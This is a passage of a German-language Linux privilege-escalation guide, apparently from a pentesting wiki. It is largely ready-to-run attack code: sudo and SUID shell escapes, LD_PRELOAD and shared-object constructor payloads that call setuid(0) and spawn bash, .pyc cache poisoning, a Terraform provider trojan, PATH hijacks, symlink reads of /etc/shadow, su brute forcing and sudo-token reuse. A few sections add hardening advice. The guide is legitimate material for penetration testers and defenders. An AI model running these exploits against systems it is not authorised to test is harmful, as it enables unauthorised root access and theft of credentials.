#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Hohe UID

Einige Linux-Versionen waren von einem Fehler betroffen, durch den Benutzer mit **UID > INT_MAX** ihre Berechtigungen ausweiten konnten. Weitere Informationen: [hier](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [hier](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) und [hier](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Nutze den Exploit** mit: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Gruppen

Prüfe, ob du **Mitglied einer Gruppe** bist, die dir Root-Berechtigungen verschaffen könnte:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Zwischenablage

Prüfe, ob sich etwas Interessantes in der Zwischenablage befindet (falls möglich)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Kennwortrichtlinie

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Bekannte Passwörter

Wenn du **ein beliebiges Passwort** der Umgebung kennst, **versuche, dich damit als jeder Benutzer anzumelden** .

### <span class="translation-source-anchor" id="su-brute"></span>Su-Brute-Force

Wenn es dir nichts ausmacht, viel Lärm zu verursachen, und die Binärdateien `su` und `timeout` auf dem Computer vorhanden sind, kannst du versuchen, Benutzer mit [su-bruteforce](https://github.com/carlospolop/su-bruteforce) per Brute-Force anzugreifen.\
Auch [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) versucht mit dem Parameter `-a`, Benutzer per Brute-Force anzugreifen.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Missbrauch beschreibbarer PATH-Verzeichnisse

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Wenn du feststellst, dass du **in ein Verzeichnis innerhalb von $PATH schreiben kannst** , kannst du möglicherweise deine Berechtigungen erweitern, indem du **eine Hintertür im beschreibbaren Verzeichnis erstellst** , die den Namen eines Befehls trägt, der von einem anderen Benutzer ausgeführt wird – idealerweise von root – und der **nicht aus einem Verzeichnis geladen wird, das in $PATH vor deinem beschreibbaren Verzeichnis liegt** .

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO und SUID

Möglicherweise darfst du einen Befehl mit sudo ausführen, oder bei ihm ist das SUID-Bit gesetzt. Überprüfe es mit:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Einige **unerwartete Befehle ermöglichen es dir, Dateien zu lesen und/oder zu schreiben oder sogar einen Befehl auszuführen**.<sup>[[8]](#references)</sup> Zum Beispiel:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Die Sudo-Konfiguration kann es einem Benutzer erlauben, einen Befehl mit den Berechtigungen eines anderen Benutzers auszuführen, ohne dessen Passwort zu kennen.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

In diesem Beispiel kann der Benutzer `demo` `vim` als `root` ausführen. Nun lässt sich ganz einfach eine Shell starten, indem man dem root-Verzeichnis einen SSH-Schlüssel hinzufügt oder `sh` aufruft.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Nicht in Anführungszeichen gesetzter Bash-Vergleich in einem sudo-Skript

In Bash ist die rechte Seite von `[[ "$protected" == $candidate ]]` ein Muster. Wenn ein sudo-Skript mit Root-Berechtigungen `candidate` aus einer vom Aufrufer kontrollierten Datei befüllt, kann ein Wert wie `prefix*` mit dem Anfang einer geschützten Zeichenfolge übereinstimmen. Unterschiedliche Erfolgs- und Fehlerpfade können dann ein Präfix-Orakel offenlegen. Setze die rechte Seite in Anführungszeichen (`[[ "$protected" == "$candidate" ]]`), wenn ein wörtlicher Gleichheitsvergleich beabsichtigt ist. Prüfe die tatsächlichen sudo-Argumente, die Herkunft der Eingabe und das beobachtbare Verhalten der Verzweigungen, bevor du einen Vergleich ohne Anführungszeichen als ausnutzbar einstufst. Das [GNU-Bash-Handbuch](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) beschreibt dieses Musterverhalten.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>PrusaSlicer-Projektdateien mit sudo

Eine uneingeschränkte, Root-fähige sudo-Freigabe für `prusaslicer` oder `prusa-slicer` sollte überprüft werden, wenn der Aufrufende das zu slicende `.3mf`-Projekt auswählen kann. Ein Projekt kann ein Nachbearbeitungsskript enthalten, das beim Export des G-Codes ausgeführt wird; speziell präparierte Projekte konnten in PrusaSlicer bis Version 2.6.1 Befehle ausführen ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Prüfen Sie die wirksame sudo-Regel, die Binärdateiversion und Hersteller-Patches, die Herkunft des Projekts sowie, ob der betreffende Exportpfad ausgeführt wird, bevor Sie zu dem Schluss kommen, dass die Privilegiengrenze überwunden werden kann. Ein fest vorgegebenes Projektargument oder eine wirksame `NOEXEC`-Richtlinie kann das Ergebnis verändern. Allein die Feststellung, dass der Slicer installiert ist, weist noch keinen Pfad zur Rechteausweitung nach.

### SETENV

Diese Direktive erlaubt dem Benutzer, beim Ausführen eines Befehls **eine Umgebungsvariable festzulegen** :

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Dieses Beispiel, **basierend auf der HTB-Maschine Admirer**, war **anfällig** für **Manipulation von PYTHONPATH** , sodass beim Ausführen des Skripts als Root eine beliebige Python-Bibliothek geladen werden konnte:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Vergiftung beschreibbarer `__pycache__`- / `.pyc`-Dateien bei von sudo erlaubten Python-Imports

Wenn ein **von sudo erlaubtes Python-Skript** ein Modul importiert, dessen Paketverzeichnis einen **beschreibbaren `__pycache__`** enthält, können Sie möglicherweise die zwischengespeicherte `.pyc`-Datei ersetzen und beim nächsten Import Code mit den Rechten des privilegierten Benutzers ausführen.<sup>[[30]](#references)</sup>

- Warum es funktioniert:
  - CPython speichert Bytecode-Caches in `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>.
  - Der Interpreter überprüft den **Header** (Magic Number + Zeitstempel-/Hash-Metadaten, die an den Quellcode gebunden sind) und führt anschließend das nach diesem Header gespeicherte serialisierte Codeobjekt aus.
  - Wenn Sie die zwischengespeicherte Datei **löschen und neu erstellen** können, weil das Verzeichnis beschreibbar ist, kann eine Root-eigene, aber nicht beschreibbare `.pyc`-Datei dennoch ersetzt werden.
- Typischer Ablauf:
  - `sudo -l` zeigt ein Python-Skript oder einen Wrapper, den Sie als Root ausführen können.
  - Dieses Skript importiert ein lokales Modul aus `/opt/app/`, `/usr/local/lib/...` usw.
  - Das `__pycache__`-Verzeichnis des importierten Moduls ist für Ihren Benutzer oder für alle beschreibbar.

Schnelle Bestandsaufnahme:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Wenn Sie das privilegierte Skript untersuchen können, ermitteln Sie die importierten Module und deren Cache-Pfad:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Vorgehensweise zum Ausnutzen:

1. Führen Sie das von sudo erlaubte Skript einmal aus, damit Python die legitime Cache-Datei erstellt, falls sie noch nicht vorhanden ist.
2. Lesen Sie die ersten 16 Bytes aus der legitimen `.pyc`-Datei aus und verwenden Sie sie in der vergifteten Datei wieder.
3. Kompilieren Sie ein Payload-Codeobjekt, serialisieren Sie es mit `marshal.dumps(...)`, löschen Sie die ursprüngliche Cache-Datei und erstellen Sie sie mit dem ursprünglichen Header plus Ihrem schädlichen Bytecode neu.
4. Führen Sie das sudo-freigegebene Skript erneut aus, damit der Import Ihre Payload als Root ausführt.

Wichtige Hinweise:

- Die Wiederverwendung des ursprünglichen Headers ist entscheidend, da Python die Cache-Metadaten mit der Quelldatei abgleicht und nicht prüft, ob der Bytecode-Inhalt tatsächlich zum Quelltext passt.
- Das ist besonders nützlich, wenn die Quelldatei Root gehört und nicht beschreibbar ist, das übergeordnete Verzeichnis `__pycache__` jedoch schon.
- `PYTHONDONTWRITEBYTECODE=1` und `python -B` verhindern, dass Python neue `.pyc`-Dateien schreibt; sie verhindern **nicht** , dass Python einen bereits gültigen, von einem Angreifer ausgetauschten Cache lädt. Entscheidend ist, ob ein Benutzer mit geringeren Berechtigungen einen Cache austauschen kann, den der privilegierte Import akzeptiert. Vor dem Laden des zwischengespeicherten Bytecodes prüft Python die Metadaten zu Zeitstempel/Größe oder Hash. Siehe die [Python-Importreferenz](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) und die [Kommandozeilendokumentation](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Minimale Form eines Proof of Concept:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Stellen Sie sicher, dass kein Verzeichnis im Python-Importpfad des privilegierten Benutzers für Benutzer mit geringeren Berechtigungen beschreibbar ist, einschließlich `__pycache__`.
- Überprüfen Sie Eigentümer und Berechtigungen der Cache-Verzeichnisse, einschließlich vorhandener `.pyc`-Dateien. Das Deaktivieren des Schreibens von Bytecode kann die Erstellung neuer Cache-Dateien verringern, macht einen austauschbaren vorhandenen Cache aber nicht unschädlich.
- Behandeln Sie lokal beschreibbare Python-Module und beschreibbare Cache-Verzeichnisse genauso wie beschreibbare Shell-Skripte oder gemeinsam genutzte Bibliotheken, die von Root ausgeführt werden.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV über sudo env_keep beibehalten → Root-Shell

Wenn sudoers `BASH_ENV` beibehält (z. B. `Defaults env_keep+="ENV BASH_ENV"`), können Sie das Startverhalten von Bash im nicht interaktiven Modus ausnutzen, um beim Aufruf eines erlaubten Befehls beliebigen Code als Root auszuführen.<sup>[[24]](#references)</sup>

- Warum das funktioniert: Bei nicht interaktiven Shells wertet Bash `$BASH_ENV` aus und bindet die angegebene Datei ein, bevor das Zielshellskript ausgeführt wird. Viele sudo-Regeln erlauben das Ausführen eines Skripts oder eines Shell-Wrappers. Wenn sudo `BASH_ENV` beibehält, wird Ihre Datei mit Root-Rechten eingebunden.<sup>[[23]](#references)</sup>

- Requirements:
  - Eine sudo-Regel, die Sie ausführen können (jedes Ziel, das `/bin/bash` nicht interaktiv aufruft, oder jedes Bash-Skript).
  - `BASH_ENV` ist in `env_keep` enthalten (prüfen mit `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Entfernen Sie `BASH_ENV` (und `ENV`) aus `env_keep`; bevorzugen Sie `env_reset`.
  - Vermeiden Sie Shell-Wrapper für sudo-freigegebene Befehle; verwenden Sie minimale Binärdateien.
  - Ziehen Sie sudo-E/A-Protokollierung und Warnmeldungen in Betracht, wenn beibehaltene Umgebungsvariablen verwendet werden.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform über sudo mit beibehaltenem HOME (!env_reset)

Wenn sudo Terraform mit höheren Berechtigungen erlaubt, ist `!env_reset` ein Hinweis darauf, zu prüfen, welche Umgebungsvariablen bei genau dieser Regel tatsächlich erhalten bleiben. Prüfen Sie den effektiven Wert von `HOME` oder `TF_CLI_CONFIG_FILE`, bevor Sie eine vom Aufrufer beschreibbare Datei `.terraformrc` oder `terraform.rc` als aktive CLI-Konfiguration behandeln. Ein Eintrag unter `provider_installation.dev_overrides` ist nur relevant, wenn der festgelegte Terraform-Befehl diesen Provider lädt und der Aufrufer dessen ausführbare Datei im ausgewählten Verzeichnis ablegen kann.<sup>[[25]](#references)</sup>

- Verweisen Sie den erforderlichen Provider auf ein beschreibbares Verzeichnis und legen Sie dort ein bösartiges Plugin mit dem Namen des Providers ab (z. B. `terraform-provider-examples`:

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform scheitert beim Go-Plugin-Handshake, führt die Payload aber vor dem Abbruch als Root aus und hinterlässt eine SUID-Shell.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR-Überschreibungen + Umgehung der Symlink-Validierung

Terraform-Variablen können über `TF_VAR_<name>`-Umgebungsvariablen übergeben werden, wenn die betreffende sudo-Regel diese beibehält. Ein **Lesen** über einen Quell-Symlink erfordert außerdem einen Provider, der dem Link folgt und das geschützte Ergebnis an ein für den aufrufenden Benutzer lesbares Ziel kopiert. Ein **Schreiben** über einen Ziel-Symlink erfordert separat einen vom aufrufenden Benutzer kontrollierten Zieleintrag und einen privilegierten Provider, der ihm beim Schreiben folgt; ein später ausgeführter geplanter Job ist nur eine mögliche Folge. Prüfen Sie vor dem Testen eines der beiden Wege mit schreibgeschützten Befehlen wie `sudo -l`, `stat` und `readlink` die genaue sudo-Berechtigung, die betreffenden `.tf`-Dateien, die ausgewählte CLI-Konfiguration und die Eigentumsverhältnisse der Pfade. Schwache lexikalische Prüfungen wie `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` lösen Symlinks nicht auf:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform löst den Symlink auf und kopiert die echte Datei `/root/root.txt` in ein für einen Angreifer lesbares Ziel. Derselbe Ansatz lässt sich verwenden, um über vorab angelegte Ziel-Symlinks in privilegierte Pfade zu **schreiben** (z. B. indem der Zielpfad des Providers auf einen Pfad innerhalb von `/etc/cron.d/` verweist).

### requiretty / !requiretty

Bei einigen älteren Distributionen kann sudo mit `requiretty` konfiguriert sein, wodurch sudo nur von einem interaktiven TTY aus ausgeführt werden kann. Ist `!requiretty` gesetzt (oder fehlt die Option), kann sudo auch in nicht interaktiven Kontexten wie Reverse-Shells, Cronjobs oder Skripten ausgeführt werden.

```bash
Defaults !requiretty
```

Dies ist für sich genommen keine direkte Schwachstelle, erweitert aber die Situationen, in denen sudo-Regeln ohne vollständiges PTY missbraucht werden können.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / unsicheres secure_path → PATH-Hijacking

Wenn `sudo -l` `env_keep+=PATH` oder einen `secure_path` mit angreiferkontrollierten Einträgen (z. B. `/home/<user>/bin`) anzeigt, kann ein nicht vollständig qualifizierter externer Befehl innerhalb des sudo-erlaubten Ziels überschattet werden.<sup>[[3]](#references)</sup> Auch ein fehlender effektiver `secure_path` sollte überprüft werden, **wenn** die sudo-Umgebung des Befehls einen vom aufrufenden Benutzer kontrollierten `PATH` beibehält; das Fehlen allein beweist nicht, dass dies der Fall ist. Lesen Sie das erlaubte Skript, ohne es auszuführen, und überprüfen Sie anschließend die genaue RunAs- und Argumentregel, den effektiven Befehlssuchpfad sowie ein früheres beschreibbares und durchsuchbares Verzeichnis, das den betreffenden Befehlsnamen enthält. Authentifizierung, `NOEXEC`, Shell-Builtins und absolute Befehlspfade können das Ergebnis beeinflussen.

- Voraussetzungen: eine sudo-Regel (oft `NOPASSWD`), die ein Skript/eine Binärdatei ausführt, das/die Befehle ohne absolute Pfade aufruft (`free`, `df`, `ps` usw.), sowie ein beschreibbarer PATH-Eintrag, der zuerst durchsucht wird.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Sudo-Ausführung mit Pfadumgehung
**Springen** , um andere Dateien zu lesen, oder **Symlinks** verwenden. Beispiel für eine sudoers-Datei: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Wenn ein **Platzhalter** verwendet wird (\*), ist es noch einfacher:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Gegenmaßnahmen**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Sudo-Befehl/SUID-Binärdatei ohne Befehlspfad

Wenn die **sudo-Berechtigung** für einen einzelnen Befehl **ohne Angabe des Pfads** erteilt wird: _hacker10 ALL= (root) less_ , können Sie dies ausnutzen, indem Sie die PATH-Variable ändern.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Diese Technik lässt sich auch verwenden, wenn eine **suid** -Binärdatei **einen anderen Befehl ausführt, ohne dessen Pfad anzugeben (überprüfen Sie immer mit** _**strings**_ **den Inhalt einer ungewöhnlichen SUID-Binärdatei)**.

[Beispiele für auszuführende Payloads.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>SUID-Binärdatei mit Befehlspfad

Wenn die **suid** -Binärdatei **einen anderen Befehl unter Angabe des Pfads ausführt**, können Sie versuchen, eine **Funktion zu exportieren** , die nach dem Befehl benannt ist, den die suid-Datei aufruft.

Wenn eine suid-Binärdatei beispielsweise _**/usr/sbin/service apache2 start**_ aufruft, müssen Sie versuchen, die Funktion zu erstellen und zu exportieren:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Wenn Sie dann die suid-Binärdatei aufrufen, wird diese Funktion ausgeführt.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Benutzerdefinierte SUID-Kopierwrapper

Ein Root-eigenes SUID-Hilfsprogramm, das Quell- und Zielpfade akzeptiert, kann zwei verschiedene Vertrauensgrenzen überschreiten. Wenn es aus einem der beiden Argumente einen Shell-Befehl zusammensetzt (zum Beispiel einen konstruierten `cp`-Befehl an `system()` übergibt), können Shell-Metazeichen einen weiteren Befehl mit den effektiven Berechtigungen des Programms ausführen. Selbst wenn es `cp` sicher und ohne Shell aufruft, kann ein uneingeschränktes Ziel beliebige privilegierte Schreibzugriffe auf Dateien wie `/etc/passwd` ermöglichen. Prüfen Sie die Verarbeitung der Argumente durch den Wrapper, das Verhalten der effektiven UID, die Beschränkungen für das Ziel und ob die kopierte Datei vom Aufrufer kontrollierte Inhalte behält. Ein allgemeiner `cp`-Fehler oder das SUID-Bit allein beweist nicht, dass einer der beiden Wege vorliegt. Erfassen Sie zunächst passiv die Binärdatei und ihre Berechtigungen, bevor Sie manuelle Tests durchführen.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Beschreibbares Skript, das von einem SUID-Wrapper ausgeführt wird

Eine häufige Fehlkonfiguration bei benutzerdefinierten Anwendungen ist ein Root-eigener SUID-Binärdatei-Wrapper, der ein Skript ausführt, während das Skript selbst für Benutzer mit geringen Berechtigungen beschreibbar ist.

Typisches Muster:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Wenn `/usr/local/bin/backup.sh` beschreibbar ist, können Sie Payload-Befehle anhängen und anschließend den SUID-Wrapper ausführen:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Schnellüberprüfungen:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Dieser Angriffsweg ist besonders häufig bei „Wartungs“- und „Backup“-Wrappern, die in `/usr/local/bin` bereitgestellt werden.

### LD_PRELOAD & **LD_LIBRARY_PATH**

Die Umgebungsvariable **LD_PRELOAD** dient dazu, eine oder mehrere gemeinsam genutzte Bibliotheken (.so-Dateien) anzugeben, die vom Loader vor allen anderen geladen werden, einschließlich der Standard-C-Bibliothek (`libc.so`). Dieser Vorgang wird als Vorladen einer Bibliothek bezeichnet.

Um jedoch die Systemsicherheit zu gewährleisten und eine Ausnutzung dieser Funktion zu verhindern, insbesondere bei **suid/sgid** -Programmen, setzt das System bestimmte Bedingungen durch:

- Bei Programmen, bei denen die tatsächliche Benutzer-ID (_ruid_) nicht mit der effektiven Benutzer-ID (_euid_) übereinstimmt, ignoriert der Loader **LD_PRELOAD** .
- Bei suid/sgid-Programmen werden nur Bibliotheken aus Standardpfaden vorgeladen, die ebenfalls suid/sgid sind.

Eine Rechteausweitung ist möglich, wenn du Befehle mit `sudo` ausführen kannst und die Ausgabe von `sudo -l` die Anweisung **env_keep+=LD_PRELOAD** enthält. Durch diese Konfiguration bleibt die Umgebungsvariable **LD_PRELOAD** erhalten und wird auch dann berücksichtigt, wenn Befehle mit `sudo` ausgeführt werden. Dadurch kann beliebiger Code mit erhöhten Rechten ausgeführt werden.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Speichere die Datei unter **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Kompiliere sie anschließend mit **diesem Befehl** :

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Erhöhe schließlich die **Rechte** durch Ausführen von

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Eine ähnliche Rechteausweitung ist möglich, wenn der Angreifer die Umgebungsvariable **LD_LIBRARY_PATH** kontrolliert, da er so den Pfad festlegt, in dem nach Bibliotheken gesucht wird.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID-Binärdatei – .so-Injection

Wenn du auf eine ungewöhnliche Binärdatei mit **SUID** -Berechtigungen stößt, solltest du überprüfen, ob sie **.so** -Dateien korrekt lädt. Führe dazu den folgenden Befehl aus:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Ein Fehler wie _„open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)“_ deutet beispielsweise auf eine mögliche Ausnutzung hin.

Um dies auszunutzen, erstellst du eine C-Datei, zum Beispiel _„/path/to/.config/libcalc.c“_, die den folgenden Code enthält:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Nach dem Kompilieren und Ausführen soll dieser Code die Rechte erhöhen, indem er Dateiberechtigungen manipuliert und eine Shell mit erhöhten Rechten startet.

Kompiliere die obige C-Datei mit folgendem Befehl zu einer Shared-Object-Datei (.so):

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Wenn du schließlich die betroffene SUID-Binärdatei ausführst, sollte der Exploit ausgelöst werden, was eine mögliche Kompromittierung des Systems ermöglicht.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Hijacking von Shared Objects

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Nachdem wir eine SUID-Binärdatei gefunden haben, die eine Bibliothek aus einem Ordner lädt, in den wir schreiben können, erstellen wir die Bibliothek mit dem benötigten Namen in diesem Ordner:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Wenn du einen Fehler wie diesen erhältst:

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

bedeutet das, dass die von dir erstellte Bibliothek eine Funktion namens `a_function_name` enthalten muss.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) ist eine kuratierte Liste von Unix-Binärdateien, die ein Angreifer ausnutzen kann, um lokale Sicherheitsbeschränkungen zu umgehen. [**GTFOArgs**](https://gtfoargs.github.io/) ist das Gleiche für Fälle, in denen du **nur Argumente einschleusen** kannst.

Das Projekt sammelt legitime Funktionen von Unix-Binärdateien, die dazu missbraucht werden können, aus eingeschränkten Shells auszubrechen, Rechte auszuweiten oder erhöhte Rechte aufrechtzuerhalten, Dateien zu übertragen, Bind- und Reverse-Shells zu starten und weitere Aufgaben nach der Kompromittierung auszuführen.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Wenn du auf `sudo -l` zugreifen kannst, kannst du mit dem Tool [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) prüfen, ob es eine Möglichkeit findet, eine der sudo-Regeln auszunutzen.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Wiederverwendung von Sudo-Tokens

Wenn du zwar **sudo-Zugriff** , aber nicht das Passwort hast, kannst du deine Rechte ausweiten, indem du **auf die Ausführung eines sudo-Befehls wartest und anschließend das Sitzungstoken übernimmst**.<sup>[[18]](#references)</sup>

Voraussetzungen für eine Rechteausweitung:

- Sie haben bereits eine Shell als Benutzer „_sampleuser_“.
- „_sampleuser_“ hat in den **letzten 15 Minuten** **`sudo` verwendet** , um etwas auszuführen (standardmäßig ist das die Gültigkeitsdauer des sudo-Tokens, mit dem wir `sudo` ohne erneute Passworteingabe verwenden können).
- `cat /proc/sys/kernel/yama/ptrace_scope` gibt 0 aus
- `gdb` ist verfügbar (Sie können es hochladen)

(Sie können `ptrace_scope` vorübergehend mit `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` aktivieren oder dauerhaft `/etc/sysctl.d/10-ptrace.conf` ändern und `kernel.yama.ptrace_scope = 0` festlegen.)

Wenn alle diese Voraussetzungen erfüllt sind, **können Sie die Rechte wie folgt ausweiten:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Der **erste Exploit** (`exploit.sh`) erstellt die Binärdatei `activate_sudo_token` in _/tmp_. Sie können damit **das sudo-Token in Ihrer Sitzung aktivieren** (Sie erhalten nicht automatisch eine Root-Shell; führen Sie `sudo su` aus):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Der **zweite Exploit** (`exploit_v2.sh`) erstellt eine sh-Shell in _/tmp_ , die **root gehört und das setuid-Bit gesetzt hat**.

```bash
bash exploit_v2.sh
